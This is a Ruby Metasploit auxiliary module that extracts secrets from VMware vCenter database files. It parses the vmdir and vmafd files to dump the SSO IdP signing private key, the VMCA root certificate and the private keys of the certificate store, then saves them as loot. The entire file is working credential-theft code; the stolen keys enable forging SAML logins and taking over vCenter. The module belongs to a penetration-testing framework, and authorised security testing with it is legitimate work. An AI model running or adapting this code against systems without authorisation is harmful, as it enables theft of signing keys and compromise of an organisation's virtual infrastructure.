##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'metasploit/framework/credential_collection'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HTTP::VmwareVcenter::Database
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'VMware vCenter Extract Secrets from vmdir / vmafd DB File',
        'Description' => %q{
          Grab certificates from the vCenter server vmdird and vmafd
          database files and adds them to loot. The vmdird MDB database file
          can be found on the live appliance under the path
          /storage/db/vmware-vmdir/data.mdb, and the DB vmafd is under path
          /storage/db/vmware-vmafd/afd.db. The vmdir database contains the
          IdP signing credential, and vmafd contains the vCenter certificate
          store. This module will accept either file from a live vCenter
          appliance, or from a vCenter appliance backup archive; either or
          both files can be supplied.
        },
        'Author' => 'npm[at]cesium137.io',
        'Platform' => [ 'linux' ],
        'DisclosureDate' => '2022-05-10',
        'License' => MSF_LICENSE,
        'References' => [
          ['URL', 'https://www.horizon3.ai/compromising-vcenter-via-saml-certificates/']
        ],
        'Actions' => [
          [
            'Dump',
            {
              'Description' => 'Dump secrets from vCenter files'
            }
          ]
        ],
        'DefaultAction' => 'Dump',
        'Notes' => {
          'Stability' => [ CRASH_SAFE ],
          'Reliability' => [ REPEATABLE_SESSION ],
          'SideEffects' => [ ARTIFACTS_ON_DISK ]
        }
      )
    )

    register_options([
      OptPath.new('VMDIR_MDB', [ false, 'Path to the vmdir data.mdb file' ]),
      OptPath.new('VMAFD_DB', [ false, 'Path to the vmafd afd.db file' ]),
      OptString.new('VC_IP', [ false, '(Optional) IPv4 address to attach to loot' ])
    ])

    register_advanced_options([
      OptInt.new('MDB_CHUNK_SIZE', [ true, 'Block size to use when scanning MDB file', 4096 ]),
      OptInt.new('MDB_STARTING_OFFSET', [ true, 'Starting offset for MDB file binary scan', 0 ])
    ])
  end

  def loot_host
    datastore['VC_IP'] || '127.0.0.1'
  end

  def vmdir_file
    datastore['VMDIR_MDB']
  end

  def vmafd_file
    datastore['VMAFD_DB']
  end

  def run
    unless vmdir_file || vmafd_file
      print_error('Please specify the path to at least one vCenter database file (VMDIR_MDB or VMAFD_DB)')
      return
    end
    if vmdir_file
      print_status("Extracting vmwSTSTenantCredential from #{vmdir_file} ...")
      extract_idp_cert
    end
    if vmafd_file
      print_status("Extracting vSphere platform certificates from #{vmafd_file} ...")
      extract_vmafd_certs
    end
  end

  def extract_vmafd_certs
    db = SQLite3::Database.open(vmafd_file)
    db.results_as_hash = true
    unless (vecs_entry_alias = db.execute('SELECT DISTINCT Alias FROM CertTable WHERE PrivateKey NOT NULL;'))
      fail_with(Msf::Exploit::Failure::NoTarget, 'Empty Alias list returned from CertTable')
    end
    vecs_entry_alias.each do |vecs_alias|
      store_label = vecs_alias['Alias'].upcase
      unless (res = db.execute("SELECT PrivateKey, CertBlob FROM CertTable WHERE Alias = '#{store_label}';").first)
        fail_with(Msf::Exploit::Failure::NoTarget, "Could not extract CertTable Alias '#{store_label}'")
      end
      priv_pem = res['PrivateKey'].encode('utf-8').delete("\000")
      pub_pem = res['CertBlob'].encode('utf-8').delete("\000")
      begin
        key = OpenSSL::PKey::RSA.new(priv_pem)
        cert = OpenSSL::X509::Certificate.new(pub_pem)
        p = store_loot(store_label, 'PEM', loot_host, key.to_pem.to_s, "#{store_label}.key", "vCenter #{store_label} Private Key")
        print_good("#{store_label} key: #{p}")
        p = store_loot(store_label, 'PEM', loot_host, cert.to_pem.to_s, "#{store_label}.pem", "vCenter #{store_label} Certificate")
        print_good("#{store_label} cert: #{p}")
      rescue OpenSSL::PKey::PKeyError
        print_error("Could not extract #{store_label} private key")
      rescue OpenSSL::X509::CertificateError
        print_error("Could not extract #{store_label} certificate")
      end
    end
  rescue SQLite3::NotADatabaseException => e
    fail_with(Msf::Exploit::Failure::NoTarget, "Error opening SQLite3 database '#{vmafd_file}': #{e.message}")
  rescue SQLite3::SQLException => e
    fail_with(Msf::Exploit::Failure::NoTarget, "Error calling SQLite3: #{e.message}")
  end

  def extract_idp_cert
    credentials = vcenter_sts_credentials(
      vmdir_file, chunk_size: datastore['MDB_CHUNK_SIZE'], offset: datastore['MDB_STARTING_OFFSET']
    )
    [
      ['idp', credentials[:key].to_pem, 'SSO_STS_IDP.key', 'vCenter SSO IdP private key'],
      ['idp', credentials[:certificate].to_pem, 'SSO_STS_IDP.pem', 'vCenter SSO IdP certificate'],
      ['vmca', credentials[:ca_certificate].to_pem, 'VMCA_ROOT.pem', 'vCenter VMCA root certificate']
    ].each do |type, pem, filename, description|
      path = store_loot(type, 'PEM', loot_host, pem, filename, description)
      print_good("#{filename}: #{path}")
    end
    nil
  rescue Msf::Exploit::Remote::HTTP::VmwareVcenter::Error => e
    elog('vCenter STS credential extraction failed', error: e)
    fail_with(Msf::Exploit::Failure::NoTarget, e.message)
  end
end
